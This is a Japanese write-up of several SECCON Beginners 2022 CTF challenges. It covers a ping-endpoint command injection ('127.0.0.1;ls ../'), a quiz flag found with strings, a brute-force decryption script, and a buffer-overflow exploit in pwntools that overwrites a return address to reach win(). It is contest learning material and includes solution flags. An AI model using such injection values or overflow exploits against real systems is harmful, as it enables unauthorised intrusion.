# Web-Util
https://util.quals.beginners.seccon.jp/

問題文で提供された添付ファイルの中にDockerfilegあり、
Webサーバ上にテキストファイルとしてフラグがあることがわかった。

```
//Dockerfile
RUN echo "ctf4b{xxxxxxxxxxxxxxxxxx}" > /flag_$(cat /dev/urandom | tr -dc "a-zA-Z0-9" | fold -w 16 | head -n 1).txt
```


サイトのソースを見ると、XSSを仕込めそうな箇所を発見

```
          if (xhr.status != 200) {
            document.getElementById("notify").innerHTML =
              "<p>Request Error : " + xhr.response + "</p>";
          } else {

```
```
BurpSuiteを使ってリクエストを修正すると、ファイル一覧が取れた。


POST /util/ping HTTP/1.1
Host: util.quals.beginners.seccon.jp
Cookie: _ga=GA1.2.558864871.1654344890; _gid=GA1.2.875114735.1654344890
Content-Length: 30
Sec-Ch-Ua: " Not A;Brand";v="99", "Chromium";v="102", "Google Chrome";v="102"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Safari/537.36
Sec-Ch-Ua-Platform: "macOS"
Content-Type: application/json
Accept: */*
Origin: https://util.quals.beginners.seccon.jp
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://util.quals.beginners.seccon.jp/
Accept-Encoding: gzip, deflate
Accept-Language: ja,en-US;q=0.9,en;q=0.8
Connection: close

{"address":"127.0.0.1;ls ../"}

/////////////////////
HTTP/1.1 200 OK
Server: nginx/1.21.6
Date: Sat, 04 Jun 2022 12:43:45 GMT
Content-Type: application/json; charset=utf-8
Content-Length: 375
Connection: close

{"result":"PING 127.0.0.1 (127.0.0.1): 56 data bytes\n64 bytes from 127.0.0.1: seq=0 ttl=42 time=0.170 ms\n\n--- 127.0.0.1 ping statistics ---\n1 packets transmitted, 1 packets received, 0% packet loss\nround-trip min/avg/max = 0.170/0.170/0.170 ms\napp\nbin\ndev\netc\nflag_A74FIBkN9sELAjOc.txt\nhome\nlib\nmedia\nmnt\nopt\nproc\nroot\nrun\nsbin\nsrv\nsys\ntmp\nusr\nvar\n"}
```
あとは、該当ファイルをcatしてフラグゲット。

# reversing - Quiz
50pt

ELFバイナリが提供される。
stringsコマンドでフラグ情報をゲットして、
ELFバイナリを実行して、各クイズに答えるとフラグがもらえる。

ctf4b{w0w_d1d_y0u_ca7ch_7h3_fl4g_1n_0n3_sh07?}

# crepto - CoughingFox
56pt

復号プログラムを作る問題。
暗号化のロジックは添付ファイルで開示されている。

暗号化された各文字ごとに、数字or小文字or大文字or記号を当てはめながら
総当りで試していくだけ。
```
import string

// encode Logic -> c = (f + i)**2 + i
cipher = [12147, 20481, 7073, 10408, 26615, 19066, 19363, 10852, 11705, 17445, 3028, 10640, 10623, 13243, 5789, 17436, 12348, 10818, 15891, 2818, 13690, 11671, 6410, 16649, 15905, 22240, 7096, 9801, 6090, 9624, 16660, 18531, 22533, 24381, 14909, 17705, 16389, 21346, 19626, 29977, 23452, 14895, 17452, 17733, 22235, 24687, 15649, 21941, 11472]

flag = []
f = "".join(string.digits + string.ascii_letters + string.punctuation)
for i in range(len(cipher)):
    for j in range(len(f)):
        for k in range(len(cipher)):
            if cipher[i] == ((ord(f[j]) + k)**2 + k):
                flag.append((k, f[j]))
                break

flag.sort(key=lambda pair: pair[0])
for key, value in flag:
    print(value, end="")
                            
```

# pwnable - BeginnersBof

87pt

win()の先頭アドレスは0x00000000004011e6
```
gdb-peda$ pdisass win
Dump of assembler code for function win:
   0x00000000004011e6 <+0>:     push   rbp
   0x00000000004011e7 <+1>:     mov    rbp,rsp
   0x00000000004011ea <+4>:     sub    rsp,0x110
   0x00000000004011f1 <+11>:    mov    esi,0x0
```

バッファオーバーフローを狙うため、
溢れる直前にブレイクを貼って、RBPレジスタまで文字列で埋める方法を探す。

```
gdb-peda$ b *main+143
gdb-peda$ r
20000
abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789
```

![[Pasted image 20220605111738.png]]

RBPレジスタに6789abcdが格納されているため、
下記文字列でwin()を呼び出せるはず。

「abcdefghijklmnopqrstuvwxyz0123456789abcd + win()リターンアドレス」

win()リターンアドレス = 0x00000000004011e6
=\xe6\x11\x40\x00\x00\x00\x00\x00

つまり、下記を打ち込めばOK
abcdefghijklmnopqrstuvwxyz0123456789abcd\xe6\x11\x40\x00\x00\x00\x00\x00

以下、pythonスクリプト
```
from pwn import *

def exploit(p, binf):
    flag_symbols = binf.symbols['win'] 
    #flag_symbols =  0x00000000004011e6
    log.info("flag symbols: {}".format(hex(flag_symbols)))

    p.sendlineafter("How long is your name?", "2000")
    offset = 40
    payload = b"A" * offset
    payload += pack(flag_symbols)

    log.info("payload: {}".format(payload))
    p.sendlineafter("What's your name?", payload)

def main():
    context(arch="amd64", os="linux")

    if args["REMOTE"]:
        p = remote("beginnersbof.quals.beginners.seccon.jp", 9000)
    else:
        p = process("./chall")
    
    binf = ELF("./chall")
    exploit(p, binf)
    p.interactive()

if __name__ == "__main__":
    main()
}
```

# pwnable - raindrop
0x00000000004010a0  system@plt

```
gdb-peda$ i functions
All defined functions:

Non-debugging symbols:
0x0000000000401000  _init
0x0000000000401090  puts@plt
0x00000000004010a0  system@plt
0x00000000004010b0  printf@plt
0x00000000004010c0  alarm@plt
0x00000000004010d0  read@plt
0x00000000004010e0  setvbuf@plt
0x00000000004010f0  _start
0x0000000000401120  _dl_relocate_static_pie
0x0000000000401130  deregister_tm_clones
0x0000000000401160  register_tm_clones
0x00000000004011a0  __do_global_dtors_aux
0x00000000004011d0  frame_dummy
0x00000000004011d6  help
0x00000000004011ed  main
0x0000000000401206  vuln
0x0000000000401277  show_stack
0x000000000040138d  init
0x00000000004013f0  __libc_csu_init
0x0000000000401460  __libc_csu_fini
0x0000000000401468  _fini
```